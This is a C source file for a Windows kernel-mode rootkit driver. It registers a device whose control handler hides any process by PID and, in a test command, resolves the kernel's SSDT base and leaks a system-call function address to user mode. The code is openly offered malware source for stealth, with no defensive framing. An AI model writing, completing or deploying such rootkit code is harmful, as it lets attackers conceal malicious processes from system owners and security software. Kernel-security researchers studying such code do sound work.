#include "driver.h"
#include "MemoryHelper.h"


PDEVICE_OBJECT g_DeviceObject = NULL; 
UNICODE_STRING g_SymbolicLink = RTL_CONSTANT_STRING(SYMLINK_NAME);
ZWQUERYSYSTEMINFORMATION g_pZwQuerySystemInformation = NULL;




VOID InitializeZwQuerySystemInformation()
{

    UNICODE_STRING routineName;
    RtlInitUnicodeString(&routineName, L"ZwQuerySystemInformation");
    g_pZwQuerySystemInformation = (ZWQUERYSYSTEMINFORMATION)MmGetSystemRoutineAddress(&routineName);

    if (!g_pZwQuerySystemInformation)
    {
        DbgPrint("[-] Failed to find ZwQuerySystemInformation\n");
    }
    else
    {
        DbgPrint("[+] ZwQuerySystemInformation found!\n");
    }
}

VOID UnloadDriver(_In_ PDRIVER_OBJECT DriverObject)
{   
    UNREFERENCED_PARAMETER(DriverObject);
    IoDeleteSymbolicLink(&g_SymbolicLink);
    IoDeleteDevice(g_DeviceObject);
    DbgPrint("[+] Driver unloaded\n");
}

NTSTATUS RootkitDispatchCreateClose(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);

    Irp->IoStatus.Status = STATUS_SUCCESS;
    Irp->IoStatus.Information = 0;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return STATUS_SUCCESS;
}

NTSTATUS RootkitDispatchDeviceControl(PDEVICE_OBJECT DeviceObject, PIRP Irp)
{
    UNREFERENCED_PARAMETER(DeviceObject);
    PIO_STACK_LOCATION ioStack = IoGetCurrentIrpStackLocation(Irp);
    NTSTATUS status = STATUS_SUCCESS;
    ULONG64 SsdtBase, funaddress;

    ULONG ioControlCode = ioStack->Parameters.DeviceIoControl.IoControlCode;
    PVOID buffer = Irp->AssociatedIrp.SystemBuffer;

    Irp->IoStatus.Information = 0; // Default, updated only if needed

    switch (ioControlCode)
    {
    case IOCTL_HIDE_PROCESS:
        if (ioStack->Parameters.DeviceIoControl.InputBufferLength >= sizeof(ULONG)) {
            ULONG pid = *(ULONG*)buffer;
            BOOL isStrict = TRUE;
            status = DKHidingProcess(pid, isStrict);
        }
        else {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;

    case IOCTL_TEST:
        if (ioStack->Parameters.DeviceIoControl.OutputBufferLength >= sizeof(SsdtBase)) {
           
           GetSsdtBase(&SsdtBase);
           GetSSDTFunctionAddress(2, SsdtBase, &funaddress);
            RtlCopyMemory(buffer, &funaddress, sizeof(funaddress));
            Irp->IoStatus.Information = sizeof(funaddress);
            status = STATUS_SUCCESS;
        }
        else {
            status = STATUS_BUFFER_TOO_SMALL;
        }
        break;

    default:
        status = STATUS_INVALID_DEVICE_REQUEST;
        break;
    }

    Irp->IoStatus.Status = status;
    IoCompleteRequest(Irp, IO_NO_INCREMENT);
    return status;
}

NTSTATUS DriverEntry(_In_ PDRIVER_OBJECT DriverObject, _In_ PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);
    NTSTATUS status;
    UNICODE_STRING devName = RTL_CONSTANT_STRING(DEVICE_NAME);
    

    status = IoCreateDevice(
        DriverObject,
        0,
        &devName,
        FILE_DEVICE_UNKNOWN,
        0,
        FALSE,
        &g_DeviceObject
    );

    if (!NT_SUCCESS(status)) {
        DbgPrint("[-] Failed to create device\n");
        return status;
    }

    status = IoCreateSymbolicLink(&g_SymbolicLink, &devName);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(g_DeviceObject);
        DbgPrint("[-] Failed to create symbolic link\n");
        return status;
    }

    for (int i = 0; i <= IRP_MJ_MAXIMUM_FUNCTION; ++i)
        DriverObject->MajorFunction[i] = RootkitDispatchCreateClose;

    DriverObject->MajorFunction[IRP_MJ_DEVICE_CONTROL] = RootkitDispatchDeviceControl;
    DriverObject->DriverUnload = UnloadDriver;



    

   

    DbgPrint("[+] Driver loaded\n");
    return STATUS_SUCCESS;
}
